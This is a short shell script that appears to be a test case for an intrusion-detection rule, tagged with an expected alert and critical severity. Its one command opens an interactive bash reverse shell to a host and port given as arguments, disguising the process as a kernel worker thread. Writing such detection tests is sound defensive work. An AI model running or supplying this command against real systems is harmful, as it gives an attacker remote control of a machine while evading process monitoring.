#!/bin/sh
# @file fake-argv0.sh
# @brief The bash shell started under the name of a kernel thread in its arguments: what a program says it is called decides nothing.
# @author Santiago Caicedo
#
# source: masquerading (ATT&CK T1036.004) applied to the bash shell
# mode: reverse-tcp
# needs: bash
# expect: alert
# rule: R1
# severity: critical

exec bash -c "exec -a '[kworker/0:1-events]' bash -i >& /dev/tcp/$1/$2 0>&1"
